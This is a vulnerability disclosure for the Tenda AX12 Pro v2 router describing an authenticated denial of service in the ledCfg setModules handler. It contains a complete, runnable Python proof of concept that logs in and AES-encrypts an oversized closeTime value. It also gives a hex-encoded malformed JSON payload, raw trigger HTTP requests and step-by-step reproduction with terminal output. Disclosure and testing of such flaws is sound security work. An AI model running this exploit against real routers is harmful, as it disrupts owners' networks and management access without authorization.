# Tenda AX12 Pro v2 - Denial of Service via Improper Input Validation in setModules (ledCfg)

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=ledCfg

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an improper input validation vulnerability in the authenticated HTTP management interface for the ledCfg configuration module. Insufficient validation of malformed request body input or oversized values supplied to the ledCfg.closeTime parameter in setModules requests disrupts the HTTP management service and device availability. An authenticated attacker with access to the web management interface can exploit this issue to cause a denial of service, and repeated requests may result in sustained service unavailability.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- A power-cycle method to restore a known-good state after each trigger (and physical access to the WPS/RESET button where the trigger causes persistent failure).

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger form | Confirmed payload | Confirmed impact |
|---|---|---|---|
| 1 | Malformed raw JSON body in `POST /;stok=<token>/goform/setModules?modules=ledCfg` | Recorded bodies of 407, 557, 2224, and 2830 bytes; canonical 407-byte body (755-byte UTF-8 logical body) reproduced 3/3. A 51-byte malformed body returned normal HTTP 200. | Connection closed without HTTP response; HTTP management unavailable or intermittently unavailable; power cycle restored service. |
| 2 | Oversized `ledCfg.closeTime` value | 1024 literal `A` characters (canonical, reproduced 3/3); 118-character non-ASCII, 4096 `B`, and 8192 `Z` values also produced health stalls. Empty string returned normal HTTP 200. | Connection closed without HTTP response; HTTP management unavailable or intermittently unavailable; power cycle restored service. |

The issue was identified by authenticated HTTP fuzzing of `setModules` and confirmed by controlled single-parameter replay and manual reproduction. Variant 1 was sent as raw JSON bytes without reserialization; the firmware request wrapper converts the Latin-1-decoded string to UTF-8, which is why the 407-byte recorded body becomes a 755-byte logical body. Variant 2 changes only `ledCfg.closeTime`; `ledCfg.ledType` did not reproduce.

**Screenshot evidence map:** Variant 1 (malformed JSON body) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png), [04_device_state_ping_case1.png](images/04_device_state_ping_case1.png). Variant 2 (oversized `ledCfg.closeTime`) → [05_poc_terminal_case2.png](images/05_poc_terminal_case2.png), [06_device_state_ping_case2.png](images/06_device_state_ping_case2.png).

**Reproduction procedure**
1. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie (see MSG).
2. Confirm pre-trigger availability with `GET /` and, for the representative PoC, send the `ledCfg` request with `ledCfg.closeTime` containing 1024 `A` characters.
3. Observe that the connection closes without an HTTP response and subsequent management requests fail or are temporarily unavailable.
4. For Variant 1, send the malformed logical body represented by the hex payload below to the same `setModules?modules=ledCfg` endpoint.
5. Power-cycle the router to restore a known-good state.

**Variant 1 malformed body (407 recorded bytes, 755 UTF-8 bytes)**
```text
7b226c6564436667223a7b226c656454797065223a22e080b6f08081935af8808081a8fc80808080b664fe8080808080af2dfc80808081835cc1b504e08187f08080aef080818dc1b45bf0808182f08081926a2ac0ab61f880808184fc808080819479e08185c0a2e08181c194fe8080808081a7fc80808080a6fc80808080b6f08080b5fe808080808184e080b82ac0abf8808080ade080b2e080b4e0819bfc80808080b7222c22636c6f736554696d65223a22f08081a45b5cfe8080808081b0fc80808080b3f0808192fe8080808080b5c0b5fe8080808081b3fc8080808184f8808080a8fc80808081b7c184fc80808081b1e080b5c19cfc80808080b9f8808080bbe0818c3ff080818de081b6fc8080808187f08080a9f88080819fe080b8f08081a7c199f0808197f880808188fe8080808081a7f8808080abfe8080808080a7fe8080808081abfe80808080819df08081b7fe8080808080b3c0a4c193fc80808081aa2dc0bbf080818fc0b845c0aff080819ff88080818ec1aaf08080adfc80808081a0644ce0819ffe8080808080a703227d7d
```

**Verification and controls**
- Variant 1 canonical body: 407-byte payload reproduced in 3/3 controlled runs; 557-byte and 2224/2830-byte payloads also produced the outage, while the 51-byte malformed control returned HTTP 200 with normal availability.
- Variant 2 canonical value: 1024 `A` characters reproduced in 3/3 controlled runs; 118-character non-ASCII, 4096 `B`, and 8192 `Z` values also produced health stalls; the empty-string control returned HTTP 200.
- Attribution: malformed bodies did not modify other parsed fields; Variant 2 changed only `ledCfg.closeTime`. `ledCfg.ledType` did not reproduce.
- Recovery: a power cycle restored service after every run; pre-trigger health was normal and the baseline request returned HTTP 200.

**Manual reproduction evidence**

The captures and output excerpts below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

**Variant 1 — Malformed raw JSON body**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/3] Logged in; received session token and AES signing key
[2/3] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=ledCfg with a malformed raw JSON body (407 bytes) (755 UTF-8 bytes) <<<
[2/3] Trigger request ended with ConnectionError after 0.01 s
[Health] after trigger: ConnectionError (unavailable)
```

![Manual reproduction terminal output for Variant 1 malformed ledCfg body](images/03_poc_terminal_case1.png)

*Manual PoC terminal output for Variant 1: the 407-byte malformed body (755 UTF-8 bytes) ends with `ConnectionError` after 0.01 seconds, and the post-trigger health check is unavailable.*

![Independent ping check after Variant 1](images/04_device_state_ping_case1.png)

*Independent ICMP check after Variant 1: replies are followed by `Destination Host Unreachable` and 47.83% packet loss; private addresses and the local shell prompt are redacted.*

**Variant 2 — Oversized `ledCfg.closeTime` value**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/3] Logged in; received session token and AES signing key
[2/3] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=ledCfg with an oversized ledCfg.closeTime value (1024 characters) (1070 UTF-8 bytes) <<<
[2/3] Trigger request ended with ConnectionError after 0.05 s
[Health] after trigger: ConnectionError (unavailable)
```

![Manual reproduction terminal output for Variant 2 ledCfg.closeTime](images/05_poc_terminal_case2.png)

*Manual PoC terminal output for Variant 2: the 1024-character `ledCfg.closeTime` request ends with `ConnectionError` after 0.05 seconds, and the post-trigger health check is unavailable.*

![Independent ping check after Variant 2](images/06_device_state_ping_case2.png)

*Independent ICMP check after Variant 2: the device becomes unreachable with `Destination Host Unreachable` and 81.82% packet loss; private addresses and the local shell prompt are redacted.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `pycryptodome`. Replace the placeholder target and credentials at the top of the script before execution.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 ledCfg.closeTime denial-of-service PoC.

Authorized testing only. Replace the placeholder target and credential values before execution.
"""
import base64
import hashlib
import json
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"
TRIGGER_VALUE = "A" * 1024
TRIGGER_BODY = json.dumps({"ledCfg": {"ledType": "manual", "closeTime": TRIGGER_VALUE}}, ensure_ascii=False, separators=(",", ":"))


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def health(label):
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/", timeout=2, allow_redirects=False)
        reachable = response.status_code in (200, 301, 302, 401, 403)
        print(f"[Health] {label}: HTTP {response.status_code} ({'reachable' if reachable else 'unavailable'})")
        return reachable
    except requests.RequestException as exc:
        print(f"[Health] {label}: {type(exc).__name__} (unavailable)")
        return False


def main():
    print("[1/4] Checking pre-trigger health...")
    health("before trigger")
    session, stok, sign = login()
    print("[2/4] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    plaintext = TRIGGER_BODY
    wire_body = wrap_body(sign, plaintext)
    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=ledCfg"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }
    print(f"[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=ledCfg with oversized ledCfg.closeTime ({len(TRIGGER_VALUE)} characters; body {len(TRIGGER_BODY.encode('utf-8'))} UTF-8 bytes) <<<")
    started = time.time()
    try:
        response = session.post(url, data=wire_body, headers=headers, timeout=(3.05, 25))
        print(f"[3/4] Response: HTTP {response.status_code}, {len(response.content)} bytes after {time.time() - started:.2f} s")
    except requests.RequestException as exc:
        print(f"[3/4] Trigger request ended with {type(exc).__name__} after {time.time() - started:.2f} s")

    health_start = time.time()
    for delay in (1, 5, 10, 15):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        health(f"at +{delay} s after trigger")


if __name__ == "__main__":
    main()
    print("[INFO] If the device is unavailable, power-cycle it before continuing.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=ledCfg HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 1443
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The logical body contains 1024 literal `A` characters in `ledCfg.closeTime` (1070 UTF-8 bytes):
```text
{"ledCfg":{"ledType":"manual","closeTime":"<1024 literal A characters>"}}
```

### Credit

```text
CRFuzzer
```
